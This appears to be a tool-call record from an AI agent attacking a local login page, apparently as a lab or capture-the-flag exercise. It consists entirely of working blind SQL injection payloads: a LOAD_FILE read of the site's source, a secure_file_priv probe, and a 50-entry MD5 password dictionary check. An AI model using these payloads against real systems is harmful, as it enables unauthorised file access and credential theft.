# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"loadfile_index","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND LOAD_FILE('/var/www/html/index.php') IS NOT NULL -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"测试 LOAD_FILE 能否读取 index.php","tool_name":"do_http_request"},{"identifier":"sfp_value","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT @@secure_file_priv) LIKE '/var/lib/mysql-files%' -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"判断 secure_file_priv 是否为 mysql-files 目录","tool_name":"do_http_request"},{"identifier":"dict_in_set_50","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT password FROM users LIMIT 1) IN (MD5('adminadmin'),MD5('administrator'),MD5('Admin@1234'),MD5('admin@2024'),MD5('admin@2025'),MD5('P@ssw0rd123'),MD5('Passw0rd123'),MD5('P@ssw0rd!'),MD5('Welcome123'),MD5('Welcome@123'),MD5('welcome123'),MD5('Password@1'),MD5('password@123'),MD5('payroll@2024'),MD5('Payroll@2024'),MD5('Hr@2024'),MD5('hr@2024'),MD5('hrportal'),MD5('HRportal'),MD5('hrportal123'),MD5('PayBuddies@2024'),MD5('paybuddies@2024'),MD5('PayBuddies2024'),MD5('paybuddies2024'),MD5('paybuddies!123'),MD5('PayBuddies!'),MD5('paybuddies2023'),MD5('employee@123'),MD5('Employee@1234'),MD5('staff@123'),MD5('admin123!'),MD5('Admin1234!'),MD5('admin@12345'),MD5('qwerty@123'),MD5('Qwerty123'),MD5('abc12345'),MD5('admin000'),MD5('test@123'),MD5('temp1234'),MD5('changeme'),MD5('Changeme123'),MD5('letmein123'),MD5('123456789a'),MD5('a123456789'),MD5('password1!'),MD5('Passw0rd!'),MD5('secret@123'),MD5('company@123'),MD5('hr12345!'),MD5('Hr123456')) -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"一次性测试 50 个候选密码的 md5 集合匹配","tool_name":"do_http_request"}],"identifier":"loadfile_and_dict_set"}
```

